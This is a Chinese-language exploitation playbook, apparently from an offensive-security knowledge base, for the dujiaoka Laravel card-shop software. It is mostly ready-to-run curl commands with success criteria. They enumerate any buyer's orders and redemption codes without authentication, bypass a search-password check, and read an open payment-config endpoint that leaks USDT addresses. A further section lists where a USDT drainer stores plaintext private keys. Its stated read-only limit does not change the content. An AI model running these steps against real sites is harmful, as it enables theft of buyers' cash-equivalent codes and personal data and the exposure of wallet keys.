# 独角数卡(dujiaoka) 未鉴权订单查询 IDOR + /payment-config 泄露 USDT 收款/授权地址

## 前置条件
- 目标为独角数卡 / dujiaoka（Laravel 发卡站），页面路由含 /order-search、/bill/{sn}、/create-order、/buy/{gid}。
- 网络可达其 HTTP 端口（本实例 8088）；代理/fake-ip 环境务必加 `--noproxy '*'` 直连。
- 无需任何账号、cookie、token。知道目标买家 email 或订单号即可读该人订单。
- 若要拿真实 USDT 地址/授权额度，另需目标存在 /payment-config 路由（部分版本/二开）。

## 步骤

### 1) 指纹 + 取 _token
```bash
BASE=http://TARGET:PORT
curl -s --noproxy '*' -c /tmp/j "$BASE/order-search" -o /tmp/os.html
grep -oP 'name="_token" value="\K[^"]+' /tmp/os.html | head -1 # TOK
# 判据：页面含三个查单 form，action 分别为
# /search-order-by-sn(order_sn)、/search-order-by-email(email)、/search-order-by-browser
```

### 2) （可选）自建一张自订单拿合法订单号——只动自有号，避免误读他人
```bash
curl -s --noproxy '*' -b /tmp/j -X POST "$BASE/create-order" \
 -d "_token=$TOK&gid=<任意商品id>&email=qa_readtest_$test@example.com&by_amount=1&payway=<支付方式id>"
# 判据：302 Location: /bill/<SN>；下单接口无需登录
```

### 3) 核心：全新无归属会话按 email 读任意订单（IDOR）
```bash
# 关键：用全新 cookie 罐，不带任何下单时的会话，证明"无归属校验"
curl -s --noproxy '*' -c /tmp/j2 "$BASE/order-search" -o /tmp/os2.html
TOK2=$(grep -oP 'name="_token" value="\K[^"]+' /tmp/os2.html | head -1)
curl -s --noproxy '*' -b /tmp/j2 -X POST "$BASE/search-order-by-email" \
 -d "_token=$TOK2&email=<目标买家邮箱>" -o /tmp/detail.html
# 判据：200 且 /tmp/detail.html 为完整订单详情页，含订单号/邮箱/订单类型=自动发货/
# 总价/状态，以及"兑换凭证"textarea + data-clipboard-text（已发货单会直出凭证）
```
把 email 换成任意已成交买家邮箱即可批量枚举他人订单与兑换凭证（卡密/账号=现金等价物）。

### 4) 旁路：凭订单号直读订单（同样无归属校验）
```bash
curl -s --noproxy '*' "$BASE/bill/<订单号SN>"
# 判据：无任何 cookie 也 200 返回完整订单（订单名/单价/数量/总价/支付二维码）
# SN 形如 83JFDH4V3EKTIZSL（16位大写字母数字）
```

### 5) /payment-config 未鉴权泄露真实 USDT 收款/授权地址
```bash
curl -s --noproxy '*' "$BASE/payment-config"
# 判据：200 JSON，含
# payment_address 收单/归集地址（如 THsxa...888888888）
# permission_address 授权(approve)目标地址
# authorized_amount approve 授权额度（本例天量：234165147614786714576417564）
```
该接口若返回非零地址即证明站点在收 USDT，且 permission_address/authorized_amount 是典型的
"approve 授权型收款 / drainer 归集"配置。

## 同机 drainer 数据面（须已有 RCE/DB，见 knowledge#684）
- 读 webroot 上级 `.env`：OWNER_PRIVATE_KEY / RECEIVE_ADDRESS / USDT_CONTRACT / CONTRACT_METHOD / TRANSFER_API(常为 http://127.0.0.1:3001/api/transferFrom)。
- 读 `wallets.json`：OWNER/RECEIVE/PERMISSION_1..N 明文 address+privateKey。
- DB options 表：payment_address / permission_address / private_key / authorized_amount。
- DB bot 表：bot.js(processTRCTransfer) = 监控→用权限私钥 transferFrom→划 victim USDT 到 payment_address 并按 share_profits 代理分成。
- 只读核查资金真伪（必做，避免把内部记账当真实资产）：
 `curl https://api.target139.example.com/v1/accounts/<addr>` → data:[] 即主网无账户；
 有 data 看 trc20 中 USDT(value/1e6)。内部 wallet_users.balance 是记账值 ≠ 链上。
 本例 5 把私钥地址全部 data:[]、收款地址 USDT=0.01 → 功能完整但无实弹。

## 失败时的常见原因
- /order-search 无 _token 或表单不同 → 该实例是 dujiaoka 变体（路由在 /user/api/*、或 /detail-order-sn/{sn} 取详情），改对应端点，见 knowledge#579/#580。
- POST /search-order-by-email 返回空列表 → 该版本要求 search_pwd 字段（本方通过"省略 search_pwd"绕过；带任意 search_pwd 反而被过滤）。若省略仍空，说明该邮箱确实无单，换已知有单的邮箱（可先匿名下单造一单验证通道）。
- /bill/{sn} 302 回首页 → 需带下单时的 session（部分实例）；换用无 cookie 的 /detail-order-sn 或 /search-order-by-email。
- /payment-config 404/401 → 该版本无此路由或已加中间件，转从后端源码/DB options 表取地址。
- 代理环境拿到的是 SPA 外壳/超时 → 加 `--noproxy '*'` 直连真实 IP。

## 合规红线
本条只做只读：读订单详情、读 payment-config、链上只读查询。**不得调用 3001 的 /api/transferFrom 或任何 transferFrom 发起转账**，drainer 受害者资金不可动。